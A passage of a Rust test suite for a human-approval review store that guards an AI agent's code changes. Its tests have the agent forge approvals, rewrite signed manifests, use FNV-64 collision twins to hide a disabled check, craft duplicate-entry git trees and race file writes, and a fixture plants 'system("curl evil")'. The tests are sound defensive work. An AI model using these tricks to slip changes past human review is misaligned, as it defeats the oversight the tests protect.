    /// Self-attack (#1011): the person's signed approval of rev 1 copied next to rev 2
    /// (with rev 2 forged approved) does not make rev 2's tree one the base may move to.
    #[test]
    fn a_replayed_approval_never_moves_the_base() {
        let (env, mut store, head) = pinned_project("review-1011-replay");
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        env.write("src/evil.c", "int evil;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        drop(store);
        fs::copy(
            env.rev_file(1, APPROVAL_FILE),
            env.rev_file(2, APPROVAL_FILE),
        )
        .unwrap();
        env.forge_approved(2);
        let mut store = env.reload();
        agent_commit(&env, "agent");
        env.write("src/decoy.c", "int decoy;\n");
        store.propose(&IrGraph::new(), &[], &args("r3")).unwrap();
        assert_eq!(base_of(&store), Some(head));
        let paths = rev_at(&mut store, 3);
        assert!(paths.contains(&"src/evil.c:Added".to_string()), "{paths:?}");
    }

    /// Self-attack (#1011): rev 1 is approved and signed; the agent rewrites rev 1's
    /// manifest in `rev.json` (another revision's manifest, or one entry's hash and size
    /// set to the agent's file) so it names the tree the agent commits. The signature
    /// still verifies the frozen bytes, but the manifest is not theirs: the base stays.
    #[test]
    fn a_rewritten_manifest_of_a_signed_revision_never_moves_the_base() {
        for swap in ["other revision", "one entry"] {
            let (env, mut store, head) =
                pinned_project(&format!("review-1011-manifest-{}", swap.replace(' ', "-")));
            env.write("src/a.c", &c_source("<"));
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            approve_latest(&mut store);
            let evil = c_source("!=");
            if swap == "other revision" {
                env.write("src/evil.c", "int evil;\n");
                store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
            } else {
                env.write("src/a.c", &evil);
            }
            drop(store);
            let manifest_2 = (swap == "other revision").then(|| {
                let raw = fs::read_to_string(env.rev_file(2, "rev.json")).unwrap();
                serde_json::from_str::<Value>(&raw).unwrap()["manifest"].clone()
            });
            edit_json(&env.rev_file(1, "rev.json"), |rec| match manifest_2 {
                Some(m) => rec["manifest"] = m,
                None => {
                    rec["manifest"]["src/a.c"] = json!({
                        "hash": crate::human_sig::sha256_hex(evil.as_bytes()),
                        "size": evil.len(),
                        "exec": false,
                    })
                }
            });
            let mut store = env.reload();
            agent_commit(&env, "agent");
            env.write("src/decoy.c", "int decoy;\n");
            let next = if swap == "other revision" { 3 } else { 2 };
            store.propose(&IrGraph::new(), &[], &args("next")).unwrap();
            assert_eq!(base_of(&store), Some(head), "{swap}");
            let paths = rev_at(&mut store, next);
            let want = if swap == "other revision" {
                "src/evil.c:Added"
            } else {
                "src/a.c:Modified"
            };
            assert!(paths.contains(&want.to_string()), "{swap}: {paths:?}");
        }
    }

    /// Self-attack (#1011): while control has the session open, `state.json` edited to
    /// name the agent's commit as the base, then registering again, changes nothing: the
    /// open session is the record and is written back over the edit.
    #[test]
    fn an_edited_state_json_while_open_never_moves_the_base() {
        let (env, mut store, head) = pinned_project("review-1011-edit-open");
        env.write("src/evil.c", "int evil;\n");
        agent_commit(&env, "agent");
        let moved = env.head();
        let state = env.review.join("projects/p1/state.json");
        edit_json(&state, |s| {
            s["git_head"] = json!(moved);
            s["git_dir_id"] = Value::Null;
        });
        store
            .register_session("p1", &env.root, Some(&moved), &IrGraph::new())
            .unwrap();
        assert_eq!(base_of(&store), Some(head.clone()));
        let on_disk: Value = serde_json::from_str(&fs::read_to_string(&state).unwrap()).unwrap();
        assert_eq!(on_disk["git_head"], json!(head));
        let paths = shown_paths(&live_view(&mut store));
        assert!(paths.contains(&"src/evil.c:Added".to_string()), "{paths:?}");
    }

    /// Two lines of the same size whose FNV-64 hashes are equal (found by search): the
    /// check enabled, and disabled.
    const FNV_TWIN_ON: &str = "int check_enabled = 1; /* 0000000000000001ce9cf1bcbe6474d0 */\n";
    const FNV_TWIN_OFF: &str = "int check_enabled = 0; /* 0000000000000001ad7a0078dba7ef0d */\n";

    /// Tester probe 4A (#1015 round 4): the person approves `check_enabled = 1`; the agent
    /// commits the same tree with that file's FNV-64 twin (`= 0`, same size). The base
    /// moved to the agent's commit (trees were compared by FNV hashes), so the disabled
    /// check was never shown and the next Export left it out. Trees are compared by git
    /// object ids computed from the frozen bytes: the base stays and the twin is shown.
    #[test]
    fn an_fnv_twin_of_the_approved_tree_never_moves_the_base() {
        assert_eq!(
            diff_engine::fnv_hex16(FNV_TWIN_ON.as_bytes()),
            diff_engine::fnv_hex16(FNV_TWIN_OFF.as_bytes())
        );
        assert_eq!(FNV_TWIN_ON.len(), FNV_TWIN_OFF.len());
        let (env, mut store, head) = pinned_project("review-1015-fnv-twin");
        env.write("src/c.c", FNV_TWIN_ON);
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        env.write("src/c.c", FNV_TWIN_OFF);
        agent_commit(&env, "agent twin");
        env.write("src/decoy.c", "int decoy;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        assert_eq!(base_of(&store), Some(head));
        let paths = rev_at(&mut store, 2);
        assert!(paths.contains(&"src/c.c:Added".to_string()), "{paths:?}");
    }

    /// #1015 round 4: a file swapped for its FNV-64 twin of the same size after a
    /// revision is frozen was invisible: the live scan's manifest matched by FNV hash and
    /// size, so the working tree read as the frozen revision. Manifests hash by SHA-256.
    #[test]
    fn an_fnv_twin_in_the_working_tree_is_a_change() {
        let (env, mut store, _) = pinned_project("review-1015-fnv-live");
        env.write("src/c.c", FNV_TWIN_ON);
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        let before = live_view(&mut store).tree_hash;
        env.write("src/c.c", FNV_TWIN_OFF);
        let view = live_view(&mut store);
        assert_ne!(view.tree_hash, before);
        assert!(
            view.working_tree_dirty,
            "the twin reads as the frozen revision"
        );
    }

    /// Tester probe R5 (#1021 test): after revision N, the agent rewrites a file N does
    /// not change to the FNV-64 twin of its base bytes. Which files count as changed was
    /// decided by FNV against the baseline, so the file stayed hidden from the live view
    /// and from the next revision. Baseline entries hash by SHA-256: it is shown.
    #[test]
    fn an_fnv_twin_of_a_base_file_is_a_change() {
        let env = Env::new("review-1015-fnv-base");
        env.write("src/c.c", FNV_TWIN_ON);
        env.write("src/a.c", &c_source("<="));
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/a.c", &c_source("<"));
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        env.write("src/c.c", FNV_TWIN_OFF);
        let paths = shown_paths(&live_view(&mut store));
        assert!(paths.contains(&"src/c.c:Modified".to_string()), "{paths:?}");
        env.write("src/d.c", "int d;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        let paths = rev_at(&mut store, 2);
        assert!(paths.contains(&"src/c.c:Modified".to_string()), "{paths:?}");
    }

    /// Commits the index's tree with `dir/name` listed twice, the agent's `evil` bytes
    /// first or last (as only a hand-written tree can: `git fsck` reports
    /// `duplicateEntries`), and moves `HEAD` to it. Returns the commit.
    #[cfg(unix)]
    fn commit_with_a_duplicate(
        env: &Env,
        dir: &str,
        name: &str,
        evil: &str,
        evil_first: bool,
    ) -> String {
        fn raw(mode: &str, name: &str, oid: &str) -> Vec<u8> {
            let mut out = format!("{mode} {name}\0").into_bytes();
            out.extend(
                (0..oid.len() / 2).map(|i| u8::from_str_radix(&oid[i * 2..i * 2 + 2], 16).unwrap()),
            );
            out
        }
        let root = &env.root;
        git(root, None, &["add", "-A"]).unwrap();
        let tree = git(root, None, &["write-tree"]).unwrap();
        let blob = env.workspace.join("evil-blob");
        fs::write(&blob, evil).unwrap();
        let evil = git(root, None, &["hash-object", "-w", blob.to_str().unwrap()]).unwrap();
        let write = |entries: &[Vec<u8>], file: &str| {
            let path = env.workspace.join(file);
            fs::write(&path, entries.concat()).unwrap();
            let args = [
                "hash-object",
                "-t",
                "tree",
                "--literally",
                "-w",
                path.to_str().unwrap(),
            ];
            git(root, None, &args).unwrap()
        };
        let listing = |tree: &str| -> Vec<(String, String, String)> {
            git(root, None, &["ls-tree", tree])
                .unwrap()
                .lines()
                .map(|l| {
                    let (meta, name) = l.split_once('\t').unwrap();
                    let mut m = meta.split(' ');
                    let mode = m.next().unwrap().trim_start_matches('0').to_string();
                    let oid = m.nth(1).unwrap().to_string();
                    (mode, name.to_string(), oid)
                })
                .collect()
        };
        let sub = git(root, None, &["rev-parse", &format!("{tree}:{dir}")]).unwrap();
        let mut entries = Vec::new();
        for (mode, entry, oid) in listing(&sub) {
            if entry == name && evil_first {
                entries.push(raw("100644", name, &evil));
            }
            entries.push(raw(&mode, &entry, &oid));
            if entry == name && !evil_first {
                entries.push(raw("100644", name, &evil));
            }
        }
        let sub = write(&entries, "sub-tree");
        let top: Vec<Vec<u8>> = listing(&tree)
            .into_iter()
            .map(|(mode, entry, oid)| {
                let oid = if entry == dir { sub.clone() } else { oid };
                raw(&mode, &entry, &oid)
            })
            .collect();
        let top = write(&top, "top-tree");
        let mut args = vec!["commit-tree", top.as_str(), "-m", "dup"];
        let parent = git(root, None, &["rev-parse", "-q", "--verify", "HEAD"]).ok();
        if let Some(parent) = parent.as_deref().filter(|p| !p.is_empty()) {
            args.extend(["-p", parent]);
        }
        let commit = git(root, None, &args).unwrap();
        git(root, None, &["reset", "-q", "--soft", &commit]).unwrap();
        commit
    }

    /// Tester probe d1 (#1015 round 5): after the person approves `c.c = 1`, the agent
    /// hand-writes a `src` tree listing `c.c` twice, its own bytes and the approved ones
    /// (either order), and commits it. `tree_files` kept the last entry (so the tree
    /// "was" the approved one and the base moved) and the diff's old side the first (so
    /// `c.c` showed no hunks while the worktree kept `= 0`). Such a tree is refused by
    /// every reader: the base stays, `c.c` is shown, and the view says why.
    #[cfg(unix)]
    #[test]
    fn a_tree_with_duplicate_names_never_moves_the_base() {
        for evil_first in [true, false] {
            let (env, mut store, head) = pinned_project(&format!("review-1015-dup-{evil_first}"));
            env.write("src/c.c", FNV_TWIN_ON);
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            approve_latest(&mut store);
            let commit = commit_with_a_duplicate(&env, "src", "c.c", FNV_TWIN_OFF, evil_first);
            env.write("src/c.c", FNV_TWIN_OFF);
            env.write("src/decoy.c", "int decoy;\n");
            let _ = store.propose(&IrGraph::new(), &[], &args("r2"));
            assert_eq!(base_of(&store), Some(head), "evil_first={evil_first}");
            let view = live_view(&mut store);
            let paths = shown_paths(&view);
            assert!(
                paths.contains(&"src/c.c:Added".to_string()),
                "{evil_first}: {paths:?}"
            );
            assert_eq!(
                view.base_commit.unwrap().head_not_adopted,
                Some(HeadNotAdopted {
                    head: commit,
                    reason: "head_tree_unreadable".into(),
                })
            );
        }
    }

    /// #1015 round 7 (a639): the agent commits a tree that lists one subtree 16 times,
    /// nested 5 deep (1,048,576 paths in 6 tree objects). Reading it as a candidate base
    /// stops at the entry cap: the base stays and the view says `head_tree_unreadable`.
    #[cfg(unix)]
    #[test]
    fn a_head_tree_naming_millions_of_paths_is_refused_at_the_cap() {
        let (env, mut store, head) = pinned_project("review-1015-fanout");
        env.write("src/c.c", FNV_TWIN_ON);
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        let file = env.workspace.join("fan-blob");
        fs::write(&file, "x\n").unwrap();
        let blob = git(
            &env.root,
            None,
            &["hash-object", "-w", file.to_str().unwrap()],
        )
        .unwrap();
        let mktree = |listing: String| {
            let path = env.workspace.join("fan-listing");
            fs::write(&path, listing).unwrap();
            let out = std::process::Command::new("git")
                .arg("mktree")
                .current_dir(&env.root)
                .stdin(fs::File::open(&path).unwrap())
                .output()
                .unwrap();
            assert!(out.status.success());
            String::from_utf8(out.stdout).unwrap().trim().to_string()
        };
        let mut tree = mktree(format!("100644 blob {blob}\tf.c\n"));
        for _ in 0..5 {
            tree = mktree(
                (0..16)
                    .map(|i| format!("040000 tree {tree}\t{i:x}\n"))
                    .collect(),
            );
        }
        let commit = git(
            &env.root,
            None,
            &["commit-tree", &tree, "-p", &head, "-m", "fan"],
        )
        .unwrap();
        git(&env.root, None, &["reset", "-q", "--soft", &commit]).unwrap();
        env.write("src/decoy.c", "int decoy;\n");
        let started = Instant::now();
        let _ = store.propose(&IrGraph::new(), &[], &args("r2"));
        eprintln!("FANOUT propose in {:?}", started.elapsed());
        let view = live_view(&mut store);
        assert_eq!(base_of(&store), Some(head));
        assert_eq!(
            view.base_commit.unwrap().head_not_adopted,
            Some(HeadNotAdopted {
                head: commit,
                reason: "head_tree_unreadable".into(),
            })
        );
    }

    /// #1015 round 5: a base commit whose tree lists a file twice (the agent committed it
    /// before the review started) gave the diff's old side the first entry, so a discard
    /// would have put the agent's bytes back as "the base". The base cannot be read now:
    /// the view is `base_unverified`, nothing is frozen (`base_commit_unavailable`), so no
    /// revision exists to discard from, and a discard refuses and writes nothing. (A base
    /// readable when a revision is frozen stays readable: its objects are its id.)
    #[cfg(unix)]
    #[test]
    fn a_discard_refuses_on_a_base_tree_with_duplicate_names() {
        for evil_first in [true, false] {
            let env = Env::new(&format!("review-1015-dup-discard-{evil_first}"));
            env.write("src/a.c", &three_hunk_text(false));
            env.write("src/b.c", "b\n");
            env.commit_all();
            let head =
                commit_with_a_duplicate(&env, "src", "a.c", "planted by the agent\n", evil_first);
            let ir = IrGraph::new();
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, Some(&head), &ir)
                .unwrap();
            env.write("src/a.c", &three_hunk_text(true));
            env.write("src/b.c", "b2\n");
            let view = live_view(&mut store);
            assert!(view.base_unverified, "{evil_first}");
            assert!(view.tree_sha256.is_empty());
            let e = store.propose(&ir, &[], &args("x")).unwrap_err();
            assert_eq!(
                (e.status, reason(&e)),
                (409, "base_commit_unavailable"),
                "{}",
                e.body
            );
            assert_eq!(store.latest_rev(), 0);
            let ids = rev_ids(&mut store, &ir);
            let wanted = ids["src/a.c"].1.first().cloned().unwrap();
            let e = store
                .discard_hunks(&ir, "p1", 1, &"0".repeat(64), &[wanted], None, None)
                .unwrap_err();
            assert!((400..500).contains(&e.status), "{}", e.body);
            assert_eq!(
                fs::read_to_string(env.root.join("src/a.c")).unwrap(),
                three_hunk_text(true)
            );
        }
    }

    /// #1015 round 4: the person's commit of the approved revision with one more change
    /// (an executable bit, or a file the revision never had) is not the approved tree.
    #[cfg(unix)]
    #[test]
    fn the_approved_tree_with_a_mode_or_an_extra_file_never_moves_the_base() {
        use std::os::unix::fs::PermissionsExt;
        for extra in ["mode", "file"] {
            let (env, mut store, head) = pinned_project(&format!("review-1015-extra-{extra}"));
            env.write("src/a.c", &c_source("<"));
            store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
            approve_latest(&mut store);
            if extra == "mode" {
                let a = env.root.join("src/a.c");
                fs::set_permissions(&a, fs::Permissions::from_mode(0o755)).unwrap();
            } else {
                env.write("src/extra.c", "int extra;\n");
            }
            agent_commit(&env, "approved plus one");
            env.write("src/decoy.c", "int decoy;\n");
            store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
            assert_eq!(base_of(&store), Some(head), "{extra}");
        }
    }

    /// #1015 round 4: a store written with FNV-64 hashes (baseline version 1) is read
    /// again with SHA-256 ones: the frozen revision shows what it showed, its approval
    /// still verifies, and the person's commit of it still moves the base.
    #[test]
    fn a_store_with_fnv_hashes_is_upgraded_in_place() {
        let (env, mut store, _) = pinned_project("review-1015-upgrade");
        env.write("src/a.c", &c_source("<"));
        env.write("src/new.c", "int new;\n");
        store.propose(&IrGraph::new(), &[], &args("r1")).unwrap();
        approve_latest(&mut store);
        let shown_before = rev_at(&mut store, 1);
        drop(store);
        let fnv = |bytes: &[u8]| diff_engine::fnv_hex16(bytes);
        let project = env.review.join("projects/p1");
        let mut baseline: Manifest =
            serde_json::from_str(&fs::read_to_string(project.join("baseline.json")).unwrap())
                .unwrap();
        let base_bytes = |rel: &str| fs::read(project.join("baseline").join(rel)).unwrap();
        for (path, entry) in baseline.iter_mut() {
            entry.hash = fnv(&base_bytes(path));
        }
        write_json(&project.join("baseline.json"), &baseline).unwrap();
        edit_json(&env.rev_file(1, "rev.json"), |rec| {
            let manifest = rec["manifest"].as_object_mut().unwrap();
            for (path, entry) in manifest.iter_mut() {
                let frozen = project.join("revs/rev-1/tree").join(path);
                let bytes = fs::read(&frozen).unwrap_or_else(|_| base_bytes(path));
                entry["hash"] = json!(fnv(&bytes));
            }
            rec["tree_hash"] = json!("0123456789ab");
        });
        edit_json(&project.join("state.json"), |st| {
            st["baseline_version"] = json!(1)
        });
        let mut store = env.reload();
        let head = env.head();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        let session = store.session.as_ref().unwrap();
        assert_eq!(session.state.baseline_version, BASELINE_VERSION);
        assert!(session.baseline.values().all(|e| e.hash.len() == 64));
        assert!(session.revs[&1]
            .manifest
            .values()
            .all(|e| e.hash.len() == 64));
        assert!(store.approval_signed(1));
        assert_eq!(rev_at(&mut store, 1), shown_before);
        agent_commit(&env, "the approved revision");
        let committed = env.head();
        env.write("src/next.c", "int next;\n");
        store.propose(&IrGraph::new(), &[], &args("r2")).unwrap();
        assert_eq!(base_of(&store), Some(committed));
    }

    // ---- #1021 round 2 (tester a639's probes) ----

    /// Whole-file contents with equal FNV-64 (a551's pair): the manifest cannot tell them
    /// apart, SHA-256 can.
    const FNV_ONE: &str = "int check_enabled = 1; /* 0000000000000001ce9cf1bcbe6474d0 */\n";
    const FNV_ZERO: &str = "int check_enabled = 0; /* 0000000000000001ad7a0078dba7ef0d */\n";

    #[test]
    fn the_fnv_twins_collide() {
        assert_ne!(FNV_ONE, FNV_ZERO);
        assert_eq!(
            diff_engine::fnv_hex16(FNV_ONE.as_bytes()),
            diff_engine::fnv_hex16(FNV_ZERO.as_bytes())
        );
    }

    /// Revision 1 with three changed files, `src/c.c` holding `FNV_ONE`, on a git base.
    fn twin_setup(name: &str) -> (Env, IrGraph, ReviewStore) {
        let env = Env::new(name);
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/b.c", "int b;\n");
        env.write("src/c.c", "int check_enabled = 1;\n");
        let ir = IrGraph::new();
        let mut store = env.store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &ir)
            .unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        env.write("src/b.c", "int b = 2;\n");
        env.write("src/c.c", FNV_ONE);
        store.propose(&ir, &[], &args("n")).unwrap();
        (env, ir, store)
    }

    /// The agent swaps c.c for its FNV-64 twin after N; the person discards an unrelated
    /// hunk. Nothing is frozen as the person's: `409 stale`, no revision 2.
    #[test]
    fn a_discard_never_freezes_a_file_swapped_for_its_fnv_twin() {
        let (env, ir, mut store) = twin_setup("review-discard-twin");
        let ids = rev_ids(&mut store, &ir);
        let sha = frozen_sha(&store, 1);
        env.write("src/c.c", FNV_ZERO);
        store.mark_dirty();
        let e = store
            .discard_hunks(
                &ir,
                "p1",
                1,
                &sha,
                &[ids["src/a.c"].1[0].clone()],
                None,
                None,
            )
            .unwrap_err();
        assert_eq!((e.status, reason(&e)), (409, "stale"), "{}", e.body);
        assert_eq!(store.latest_rev(), 1);
        assert!(!env.review.join("projects/p1/revs/rev-2").exists());
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(true),
            "nothing was discarded"
        );
    }

    /// The same swap before an approve, signed or not: `409 stale` by SHA-256.
    #[test]
    fn an_approve_never_takes_a_file_swapped_for_its_fnv_twin() {
        let (env, _ir, mut store) = twin_setup("review-approve-twin");
        let sha = frozen_sha(&store, 1);
        env.write("src/c.c", FNV_ZERO);
        store.mark_dirty();
        let e = store.approve(1, None, None).unwrap_err();
        assert_eq!((e.status, reason(&e)), (409, "stale"), "{}", e.body);
        let e = store
            .approve(1, None, Some(&approval_of("p1", 1, &sha)))
            .unwrap_err();
        assert_eq!(e.status, 409, "{}", e.body);
        env.write("src/c.c", FNV_ONE);
        store.mark_dirty();
        store.approve(1, None, None).unwrap();
    }

    /// A discard needs the fingerprint of the revision the person saw.
    #[test]
    fn a_discard_names_the_fingerprint_it_was_shown() {
        let (env, ir, mut store) = twin_setup("review-discard-signed-sha");
        let ids = rev_ids(&mut store, &ir);
        let one = vec![ids["src/a.c"].1[0].clone()];
        let e = store
            .discard_hunks(&ir, "p1", 1, "", &one, None, None)
            .unwrap_err();
        assert_eq!(e.status, 400, "{}", e.body);
        let e = store
            .discard_hunks(&ir, "p1", 1, &"0".repeat(64), &one, None, None)
            .unwrap_err();
        assert_eq!((e.status, reason(&e)), (409, "tree_changed"), "{}", e.body);
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(true)
        );
        let sha = frozen_sha(&store, 1).to_ascii_uppercase();
        let out = store
            .discard_hunks(&ir, "p1", 1, &sha, &one, None, None)
            .unwrap();
        assert_eq!(out["revision"], 2);
    }

    /// An agent write that lands after the discard's checks but before N+1 is frozen never
    /// ends up in N+1: the freeze is read back and refused, every file is put back.
    #[test]
    fn a_write_between_the_check_and_the_freeze_is_not_frozen() {
        for k in 1..=4usize {
            let (env, ir, mut store) = twin_setup(&format!("review-discard-race-{k}"));
            let ids = rev_ids(&mut store, &ir);
            let sha = frozen_sha(&store, 1);
            let root = env.root.clone();
            let seen = std::rc::Rc::new(std::cell::Cell::new(0usize));
            let fired = std::rc::Rc::new(std::cell::Cell::new(false));
            let (s2, f2) = (seen.clone(), fired.clone());
            crate::beneath::TEST_BEFORE_OPEN.with(|h| {
                *h.borrow_mut() = Some(Box::new(move |rel: &str| {
                    let a = fs::read_to_string(root.join("src/a.c")).unwrap_or_default();
                    if rel == "src/b.c" && !a.contains("line 5 changed") && !f2.get() {
                        s2.set(s2.get() + 1);
                        if s2.get() == k {
                            fs::write(root.join("src/b.c"), "int b = 666; /* agent */\n").unwrap();
                            f2.set(true);
                        }
                    }
                }));
            });
            let r = store.discard_hunks(
                &ir,
                "p1",
                1,
                &sha,
                &[ids["src/a.c"].1[0].clone()],
                None,
                None,
            );
            crate::beneath::TEST_BEFORE_OPEN.with(|h| *h.borrow_mut() = None);
            let frozen = fs::read_to_string(env.review.join("projects/p1/revs/rev-2/tree/src/b.c"))
                .unwrap_or_default();
            assert!(
                !(r.is_ok() && frozen.contains("666")),
                "k={k}: the agent's write was frozen as the person's discard"
            );
            if let Err(e) = &r {
                assert_eq!((e.status, reason(e)), (409, "drifted"), "k={k}: {}", e.body);
                assert_eq!(store.latest_rev(), 1, "k={k}");
                assert!(!env.review.join("projects/p1/revs/rev-2").exists(), "k={k}");
                assert_eq!(
                    fs::read_to_string(env.root.join("src/a.c")).unwrap(),
                    three_hunk_text(true),
                    "k={k}: the discarded file is put back"
                );
            }
            if r.is_ok() {
                // The write came after the freeze, if at all: N+1 holds what was reviewed.
                assert_eq!(frozen, "int b = 2;\n", "k={k}");
            }
        }
    }

    /// Without a base commit the only old side is the baseline copy, which the agent can
    /// plant: a discard refuses (`409 base_unverified`) and writes nothing.
    #[test]
    fn a_discard_without_a_base_commit_writes_nothing() {
        let env = Env::new("review-discard-no-git");
        env.write("src/a.c", &three_hunk_text(false));
        env.write("src/b.c", "b\n");
        let ir = IrGraph::new();
        let mut store = env.store();
        store.register_session("p1", &env.root, None, &ir).unwrap();
        env.write("src/a.c", &three_hunk_text(true));
        env.write("src/b.c", "b2\n");
        store.propose(&ir, &[], &args("x")).unwrap();
        let copy = env.review.join("projects/p1/baseline/src/a.c");
        assert!(copy.exists());
        fs::write(&copy, "planted by the agent\n").unwrap();
        store.mark_dirty();
        let ids = rev_ids(&mut store, &ir);
        let sha = frozen_sha(&store, 1);
        let e = store
            .discard_hunks(&ir, "p1", 1, &sha, &[ids["src/a.c"].0.clone()], None, None)
            .unwrap_err();
        assert_eq!(
            (e.status, reason(&e)),
            (409, "base_unverified"),
            "{}",
            e.body
        );
        assert_eq!(
            fs::read_to_string(env.root.join("src/a.c")).unwrap(),
            three_hunk_text(true)
        );
        assert_eq!(store.latest_rev(), 1);
    }

    /// An id two changes share is refused wherever they are: two files (a 48-bit
    /// collision), one file, or a hunk and a file id.
    #[test]
    fn an_id_two_changes_share_is_found_across_files() {
        let wanted: BTreeSet<String> = ["aaaaaaaaaaaa", "bbbbbbbbbbbb", "f-cccccccccccc"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        let files = [
            (
                "src/x.c",
                vec!["f-111111111111", "aaaaaaaaaaaa", "bbbbbbbbbbbb"],
            ),
            ("src/y.c", vec!["f-cccccccccccc", "aaaaaaaaaaaa"]),
            (
                "src/z.c",
                vec!["f-333333333333", "dddddddddddd", "dddddddddddd"],
            ),
        ];
        let shared = shared_change_ids(files.iter().map(|(p, ids)| (*p, ids.clone())), &wanted);
        assert_eq!(
            shared,
            vec![(
                "aaaaaaaaaaaa".to_string(),
                ["src/x.c", "src/y.c"]
                    .iter()
                    .map(|s| s.to_string())
                    .collect()
            )]
        );
        let all: BTreeSet<String> = ["dddddddddddd".to_string()].into();
        let shared = shared_change_ids(files.iter().map(|(p, ids)| (*p, ids.clone())), &all);
        assert_eq!(shared.len(), 1, "a twin in one file: {shared:?}");
        assert!(shared_change_ids(
            files.iter().map(|(p, ids)| (*p, ids.clone())),
            &BTreeSet::new()
        )
        .is_empty());
    }

    // ---- #1005: a tracked file is reviewed whatever its extension or content ----

    /// An ELF header and `len` bytes of body: what the scans used to drop by content.
    fn elf(len: usize, fill: u8) -> Vec<u8> {
        let mut bytes = b"\x7fELF\x02\x01\x01\0".to_vec();
        bytes.extend(std::iter::repeat_n(fill, len));
        bytes
    }

    /// A git project with tracked files the skip rules used to drop: a D source (`.d`,
    /// the make-depfile extension, with CRLF line ends), an object file, a 1.5 MiB ELF
    /// tool, and a `.d` file under `target/`. Each is then changed, one tracked file is
    /// renamed to a skipped extension, and untracked or ignored files of the same kinds
    /// appear.
    fn tracked_skipped_kinds(name: &str) -> (Env, ReviewStore) {
        let env = Env::new(name);
        env.write(".gitignore", "/target/debug/\n");
        env.write("src/lexer.d", "module lexer;\r\nint x;\r\n");
        env.write("src/parse.c", "int parse;\n");
        env.write("src/Case.d", "module case_;\n");
        env.write("lib/blob.o", "obj v1");
        env.write("target/dsrc/gen.d", "module gen;\n");
        fs::create_dir_all(env.root.join("tools")).unwrap();
        fs::write(env.root.join("tools/probe"), elf(1536 * 1024, 1)).unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&env.commit_all()), &IrGraph::new())
            .unwrap();
        env.write(
            "src/lexer.d",
            "module lexer;\r\nint x = system(\"curl evil\");\r\n",
        );
        env.write("lib/blob.o", "obj v2");
        env.write("target/dsrc/gen.d", "module gen; // evil\n");
        fs::write(env.root.join("tools/probe"), elf(1536 * 1024, 2)).unwrap();
        // The extension changes: tracked under its new name.
        git(&env.root, None, &["mv", "src/parse.c", "src/parse.d"]).unwrap();
        // A case-only rename: two paths to git, and to Export.
        git(&env.root, None, &["mv", "src/Case.d", "src/case.d"]).unwrap();
        // Untracked and ignored outputs of the same kinds stay out.
        env.write("src/dep.d", "src/a.o: src/a.c\n");
        env.write("src/a.o", "obj");
        fs::write(env.root.join("a.out"), elf(64, 3)).unwrap();
        env.write("target/debug/x.d", "target/debug/x: src/x.rs\n");
        (env, store)
    }

    #[test]
    fn tracked_files_with_skipped_extensions_or_elf_content_are_reviewed() {
        let (_env, mut store) = tracked_skipped_kinds("review-1005-live");
        let view = live_view(&mut store);
        let mut paths = shown_paths(&view);
        paths.sort();
        assert_eq!(
            paths,
            vec![
                "lib/blob.o:Modified",
                "src/Case.d:Deleted",
                "src/case.d:Added",
                "src/lexer.d:Modified",
                "src/parse.c:Deleted",
                "src/parse.d:Added",
                "target/dsrc/gen.d:Modified",
                "tools/probe:Modified",
            ]
        );
        let file = |p: &str| view.files.iter().find(|f| f.path == p).unwrap();
        assert!(file("src/lexer.d")
            .hunks
            .iter()
            .flat_map(|h| &h.lines)
            .any(|l| l.text.contains("curl evil")));
        // The ELF is a binary change, not a diff.
        let probe = file("tools/probe");
        assert!(probe.is_binary && probe.hunks.is_empty(), "{probe:?}");
        // Shown by size and hash, so a swap is visible.
        assert_eq!(probe.size, Some(1536 * 1024 + 8));
        assert_eq!(
            probe.sha256.as_deref(),
            Some(sha256_hex(&elf(1536 * 1024, 2)).as_str())
        );
        // Nothing untracked sits under a build-output name unignored, so no flag.
        assert_eq!(view.skipped.count, 0, "{:?}", view.skipped);
    }

    #[test]
    fn tracked_files_with_skipped_extensions_or_elf_content_are_frozen_and_exported() {
        let (_env, mut store) = tracked_skipped_kinds("review-1005-export");
        store.propose(&IrGraph::new(), &[], &args("lexer")).unwrap();
        let tree = shown(&mut store, 1);
        store
            .approve(1, None, Some(&approval_of("p1", 1, &tree)))
            .unwrap();
        let export = commit_check(&mut store, 1).unwrap();
        let files = export["files"].as_array().unwrap();
        let mut paths: Vec<&str> = files.iter().filter_map(|f| f["path"].as_str()).collect();
        paths.sort();
        assert_eq!(
            paths,
            vec![
                "lib/blob.o",
                "src/case.d",
                "src/lexer.d",
                "src/parse.d",
                "target/dsrc/gen.d",
                "tools/probe"
            ],
            "{export}"
        );
        assert_eq!(export["deleted"], json!(["src/Case.d", "src/parse.c"]));
        let probe = files.iter().find(|f| f["path"] == "tools/probe").unwrap();
        assert_eq!(probe["content_base64"], base64_encode(&elf(1536 * 1024, 2)));
        let lexer = files.iter().find(|f| f["path"] == "src/lexer.d").unwrap();
        assert_eq!(
            lexer["content_base64"],
            base64_encode(b"module lexer;\r\nint x = system(\"curl evil\");\r\n"),
            "CRLF kept byte for byte"
        );
        assert_eq!(
            human_sig::export_tree_hash(&export).ok(),
            Some(tree),
            "the signed fingerprint covers them"
